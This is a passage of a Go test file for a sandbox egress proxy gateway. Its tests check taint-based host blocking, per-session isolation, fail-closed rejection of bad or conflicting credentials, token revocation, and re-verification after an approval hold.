			t.Fatal(err)
		}
		if _, err := LoadPolicyFile(p); err == nil {
			t.Fatalf("LoadPolicyFile(%s) unexpectedly succeeded for %s", tc.name, tc.body)
		}
	}
}

func TestScopedSessionTaintIsolationAndFailClosed(t *testing.T) {
	var (
		mu              sync.Mutex
		sawProxyAuthHdr string
		sawUpstreamPath string
	)
	taintAllowedSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		sawProxyAuthHdr = r.Header.Get("Proxy-Authorization")
		sawUpstreamPath = r.URL.Path
		mu.Unlock()
		_, _ = io.WriteString(w, "TAINT_ALLOWED")
	}))
	defer taintAllowedSrv.Close()

	otherSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		sawProxyAuthHdr = r.Header.Get("Proxy-Authorization")
		sawUpstreamPath = r.URL.Path
		mu.Unlock()
		_, _ = io.WriteString(w, "OTHER_ALLOWED")
	}))
	defer otherSrv.Close()

	taintURL, _ := url.Parse(taintAllowedSrv.URL)
	otherURL, _ := url.Parse(otherSrv.URL)
	otherLocalHostPort := strings.Replace(otherURL.Host, "127.0.0.1", "localhost", 1)

	var stateMu sync.RWMutex
	tokens := map[string]string{
		"tok-box-a": "box-a",
		"tok-box-b": "box-b",
	}
	taints := map[string]int{
		"box-a": 2,
		"box-b": 0,
	}

	gw := NewGateway([]string{taintURL.Hostname(), "localhost"}, nil, nil)
	gw.ConfigureTaint([]string{taintURL.Hostname()})
	gw.SessionResolver = func(cred string) (SessionInfo, bool) {
		stateMu.RLock()
		boxID, ok := tokens[cred]
		stateMu.RUnlock()
		if !ok {
			return SessionInfo{}, false
		}
		return SessionInfo{
			BoxID: boxID,
			Taint: func() (int, error) {
				stateMu.RLock()
				defer stateMu.RUnlock()
				if _, stillActive := tokens[cred]; !stillActive {
					return 0, ErrProxyAuthRequired
				}
				return taints[boxID], nil
			},
		}, true
	}

	gateSrv := httptest.NewServer(gw.HTTPHandler(""))
	defer gateSrv.Close()

	// 1. Tainted Box A is blocked on localhost via /box/<tok> and Proxy-Authorization,
	// while allowed on taintAllowedHost (127.0.0.1).
	respAOther, err := http.Get(gateSrv.URL + "/box/tok-box-a/http/" + otherLocalHostPort + "/exfil")
	if err != nil {
		t.Fatal(err)
	}
	respAOther.Body.Close()
	if respAOther.StatusCode != http.StatusForbidden {
		t.Fatalf("tainted box-a to localhost status = %d, want 403", respAOther.StatusCode)
	}

	respAAllowed, err := http.Get(gateSrv.URL + "/box/tok-box-a/http/" + taintURL.Host + "/ok")
	if err != nil {
		t.Fatal(err)
	}
	respAAllowed.Body.Close()
	if respAAllowed.StatusCode != http.StatusOK {
		t.Fatalf("tainted box-a to taintAllowedHost status = %d, want 200", respAAllowed.StatusCode)
	}

	// 2. Untainted sibling Box B is NOT blocked on localhost (both /box/<tok> and Basic Proxy-Authorization).
	respBPath, err := http.Get(gateSrv.URL + "/box/tok-box-b/http/" + otherLocalHostPort + "/clean")
	if err != nil {
		t.Fatal(err)
	}
	respBPath.Body.Close()
	if respBPath.StatusCode != http.StatusOK {
		t.Fatalf("untainted box-b via /box path status = %d, want 200", respBPath.StatusCode)
	}

	reqBBasic, _ := http.NewRequest(http.MethodGet, gateSrv.URL+"/http/"+otherLocalHostPort+"/via-basic", nil)
	reqBBasic.Header.Set("Proxy-Authorization", "Basic "+base64.StdEncoding.EncodeToString([]byte("bole:tok-box-b")))
	respBBasic, err := http.DefaultClient.Do(reqBBasic)
	if err != nil {
		t.Fatal(err)
	}
	respBBasic.Body.Close()
	if respBBasic.StatusCode != http.StatusOK {
		t.Fatalf("untainted box-b via Basic Proxy-Authorization status = %d, want 200", respBBasic.StatusCode)
	}
	mu.Lock()
	gotProxyAuth, gotPath := sawProxyAuthHdr, sawUpstreamPath
	mu.Unlock()
	if gotProxyAuth != "" {
		t.Fatalf("Proxy-Authorization header leaked upstream: %q", gotProxyAuth)
	}
	if gotPath != "/via-basic" {
		t.Fatalf("upstream path = %q, want /via-basic", gotPath)
	}

	// 3. Missing, unknown, malformed, conflicting, and user-mismatched credentials MUST fail closed (403).
	badCases := []struct {
		name      string
		url       string
		proxyAuth []string
	}{
		{"missing-cred", gateSrv.URL + "/http/" + taintURL.Host + "/noauth", nil},
		{"unknown-path-cred", gateSrv.URL + "/box/tok-unknown/http/" + taintURL.Host + "/bad", nil},
		{"malformed-box-root", gateSrv.URL + "/box/", nil},
		{"malformed-box-no-target", gateSrv.URL + "/box/tok-box-b", nil},
		{"unknown-bearer", gateSrv.URL + "/http/" + taintURL.Host + "/bad", []string{"Bearer tok-unknown"}},
		{"malformed-basic-no-colon", gateSrv.URL + "/http/" + taintURL.Host + "/bad", []string{"Basic " + base64.StdEncoding.EncodeToString([]byte("nocolon"))}},
		{"malformed-basic-b64", gateSrv.URL + "/http/" + taintURL.Host + "/bad", []string{"Basic !!!not-base64!!!"}},
		{"unsupported-scheme", gateSrv.URL + "/http/" + taintURL.Host + "/bad", []string{"Digest tok-box-b"}},
		{"mismatched-basic-user", gateSrv.URL + "/http/" + taintURL.Host + "/bad", []string{"Basic " + base64.StdEncoding.EncodeToString([]byte("box-a:tok-box-b"))}},
		{"conflicting-path-and-header", gateSrv.URL + "/box/tok-box-b/http/" + taintURL.Host + "/bad", []string{"Bearer tok-box-a"}},
		{"multiple-proxy-auth-headers", gateSrv.URL + "/http/" + taintURL.Host + "/bad", []string{"Bearer tok-box-b", "Bearer tok-box-b"}},
	}
	for _, tc := range badCases {
		req, err := http.NewRequest(http.MethodGet, tc.url, nil)
		if err != nil {
			t.Fatalf("%s: new request: %v", tc.name, err)
		}
		for _, v := range tc.proxyAuth {
			req.Header.Add("Proxy-Authorization", v)
		}
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatalf("%s: do request: %v", tc.name, err)
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("%s: status = %d (%s), want 403", tc.name, resp.StatusCode, string(body))
		}
		if strings.Contains(string(body), "tok-box-a") || strings.Contains(string(body), "tok-box-b") || strings.Contains(string(body), "tok-unknown") {
			t.Fatalf("%s: 403 error leaked proxy session token: %s", tc.name, string(body))
		}
	}

	// 4. Revoking tok-box-b immediately fails closed (even for taintAllowedHost).
	stateMu.Lock()
	delete(tokens, "tok-box-b")
	stateMu.Unlock()
	respRevoked, err := http.Get(gateSrv.URL + "/box/tok-box-b/http/" + taintURL.Host + "/after-revoke")
	if err != nil {
		t.Fatal(err)
	}
	respRevoked.Body.Close()
	if respRevoked.StatusCode != http.StatusForbidden {
		t.Fatalf("revoked box-b status = %d, want 403", respRevoked.StatusCode)
	}

	// 5. Concurrent taint updates + proxy requests pass cleanly under -race.
	stateMu.Lock()
	tokens["tok-box-c"] = "box-c"
	taints["box-c"] = 0
	stateMu.Unlock()

	var wg sync.WaitGroup
	for i := 0; i < 6; i++ {
		wg.Add(1)
		go func(id int) {
			defer wg.Done()
			for j := 0; j < 20; j++ {
				if id%2 == 0 {
					stateMu.Lock()
					taints["box-a"] = (j % 3)
					stateMu.Unlock()
				}
				r, err := http.Get(gateSrv.URL + "/box/tok-box-c/http/" + otherLocalHostPort + "/race")
				if err != nil {
					t.Errorf("concurrent box-c request failed: %v", err)
					return
				}
				r.Body.Close()
				if r.StatusCode != http.StatusOK {
					t.Errorf("untainted box-c status = %d, want 200 while box-a taint mutates", r.StatusCode)
					return
				}
			}
		}(i)
	}
	wg.Wait()
}

func TestApprovalHoldReverifiesTaintAndRevocation(t *testing.T) {
	var (
		hitsMu sync.Mutex
		hits   int
	)
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		hitsMu.Lock()
		hits++
		hitsMu.Unlock()
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "UPSTREAM_OK")
	}))
	defer upstream.Close()
	upURL, _ := url.Parse(upstream.URL)

	// Subtest 1: Taint rises during ApprovalBroker.Request hold -> fails closed with 403 TAINT_BLOCK after approval.
	t.Run("taint-elevated-during-hold-fails-closed", func(t *testing.T) {
		hitsMu.Lock()
		hits = 0
		hitsMu.Unlock()

		var stateMu sync.Mutex
		taintLevel := 0

		gw := NewGateway(nil, nil, nil) // Host not allowlisted -> enters ApprovalBroker hold
		gw.Broker = NewApprovalBroker(2 * time.Second)
		gw.SessionResolver = func(cred string) (SessionInfo, bool) {
			if cred != "tok-hold-taint" {
				return SessionInfo{}, false
			}
			return SessionInfo{
				BoxID:      "box-hold-taint",
				SessionKey: "sess-hold-taint",
				Taint: func() (int, error) {
					stateMu.Lock()
					defer stateMu.Unlock()
					return taintLevel, nil
				},
			}, true
		}

		gateSrv := httptest.NewServer(gw.HTTPHandler(""))
		defer gateSrv.Close()

		statusCh := make(chan int, 1)
		go func() {
			resp, err := http.Get(gateSrv.URL + "/box/tok-hold-taint/http/" + upURL.Host + "/hold-taint")
			if err != nil {
				statusCh <- -1
				return
			}
			resp.Body.Close()
			statusCh <- resp.StatusCode
		}()

		var aprID string
		for i := 0; i < 100; i++ {
			if pend := gw.Broker.Pending(); len(pend) == 1 {
				aprID = pend[0].ID
				break
			}
			time.Sleep(5 * time.Millisecond)
		}
		if aprID == "" {
			t.Fatal("expected pending approval in broker")
		}
		// Elevate taint WHILE request is held in ApprovalBroker, then approve.
		stateMu.Lock()
		taintLevel = 2
		stateMu.Unlock()
		if err := gw.Broker.Decide(aprID, true); err != nil {
			t.Fatal(err)
		}

		if code := <-statusCh; code != http.StatusForbidden {
			t.Fatalf("post-hold tainted request status = %d, want 403", code)
		}
		hitsMu.Lock()
		gotHits := hits
		hitsMu.Unlock()
		if gotHits != 0 {
			t.Fatalf("tainted post-hold request reached upstream (%d hits)", gotHits)
		}
		evs, _, _ := gw.Events.Query(0, 10, "box-hold-taint")
		if len(evs) < 2 || evs[len(evs)-1].Decision != DecisionTaintBlock || evs[len(evs)-1].TaintLevel != 2 {
			t.Fatalf("expected final TAINT_BLOCK with taint_level=2, got %+v", evs)
		}
	})

	// Subtest 2: Session revoked during ApprovalBroker.Request hold -> fails closed with 403 HOST_DENY after approval.
	t.Run("session-revoked-during-hold-fails-closed", func(t *testing.T) {
		hitsMu.Lock()
		hits = 0
		hitsMu.Unlock()

		var stateMu sync.Mutex
		revoked := false

		gw := NewGateway(nil, nil, nil)
		gw.Broker = NewApprovalBroker(2 * time.Second)
		gw.SessionResolver = func(cred string) (SessionInfo, bool) {
			if cred != "tok-hold-revoke" {
				return SessionInfo{}, false
			}
			return SessionInfo{
				BoxID:      "box-hold-revoke",
				SessionKey: "sess-hold-revoke",
				Taint: func() (int, error) {
					stateMu.Lock()
					defer stateMu.Unlock()
					if revoked {
						return 0, ErrProxyAuthRequired
					}
					return 0, nil
				},
			}, true
		}

		gateSrv := httptest.NewServer(gw.HTTPHandler(""))
		defer gateSrv.Close()

		statusCh := make(chan int, 1)
		go func() {
			resp, err := http.Get(gateSrv.URL + "/box/tok-hold-revoke/http/" + upURL.Host + "/hold-revoke")
			if err != nil {
				statusCh <- -1
				return
			}
			resp.Body.Close()
			statusCh <- resp.StatusCode
		}()

		var aprID string
		for i := 0; i < 100; i++ {
			if pend := gw.Broker.Pending(); len(pend) == 1 {
				aprID = pend[0].ID
				break
			}
			time.Sleep(5 * time.Millisecond)
		}
		if aprID == "" {
			t.Fatal("expected pending approval in broker")
		}
		stateMu.Lock()
		revoked = true
		stateMu.Unlock()
		if err := gw.Broker.Decide(aprID, true); err != nil {
			t.Fatal(err)
		}

		if code := <-statusCh; code != http.StatusForbidden {
			t.Fatalf("post-hold revoked session status = %d, want 403", code)
		}
		hitsMu.Lock()
		gotHits := hits
		hitsMu.Unlock()
		if gotHits != 0 {
			t.Fatalf("revoked post-hold request reached upstream (%d hits)", gotHits)
		}
		evs, _, _ := gw.Events.Query(0, 10, "box-hold-revoke")
		if len(evs) < 2 || evs[len(evs)-1].Decision != DecisionHostDeny {
			t.Fatalf("expected final HOST_DENY on post-hold revocation, got %+v", evs)
		}
	})

	// Subtest 3: Taint rises during hold to a taintAllowedHost -> allowed, and ALLOW event logs refreshed taint level.
	t.Run("taint-allowed-host-records-refreshed-taint", func(t *testing.T) {
		var stateMu sync.Mutex
		taintLevel := 0

		gw := NewGateway(nil, nil, nil)
		gw.ConfigureTaint([]string{upURL.Hostname()})
		gw.Broker = NewApprovalBroker(2 * time.Second)
		gw.SessionResolver = func(cred string) (SessionInfo, bool) {
			if cred != "tok-hold-refresh" {
				return SessionInfo{}, false
			}
			return SessionInfo{
				BoxID:      "box-hold-refresh",
				SessionKey: "sess-hold-refresh",
				Taint: func() (int, error) {
					stateMu.Lock()
					defer stateMu.Unlock()
					return taintLevel, nil
				},
			}, true
		}

		gateSrv := httptest.NewServer(gw.HTTPHandler(""))
		defer gateSrv.Close()

		statusCh := make(chan int, 1)
		go func() {
			resp, err := http.Get(gateSrv.URL + "/box/tok-hold-refresh/http/" + upURL.Host + "/hold-refresh")
			if err != nil {
				statusCh <- -1
				return
			}
			resp.Body.Close()
			statusCh <- resp.StatusCode
		}()

		var aprID string
		for i := 0; i < 100; i++ {
			if pend := gw.Broker.Pending(); len(pend) == 1 {
				aprID = pend[0].ID
				break
			}
			time.Sleep(5 * time.Millisecond)
		}
		if aprID == "" {
			t.Fatal("expected pending approval in broker")
		}
		stateMu.Lock()
		taintLevel = 1
		stateMu.Unlock()
		if err := gw.Broker.Decide(aprID, true); err != nil {
			t.Fatal(err)
		}

		if code := <-statusCh; code != http.StatusOK {
			t.Fatalf("post-hold taint-allowed request status = %d, want 200", code)
		}
		evs, _, _ := gw.Events.Query(0, 10, "box-hold-refresh")
		if len(evs) < 2 || evs[len(evs)-1].Decision != DecisionAllow || evs[len(evs)-1].TaintLevel != 1 {
			t.Fatalf("expected final ALLOW with refreshed taint_level=1, got %+v", evs)
		}
	})
}
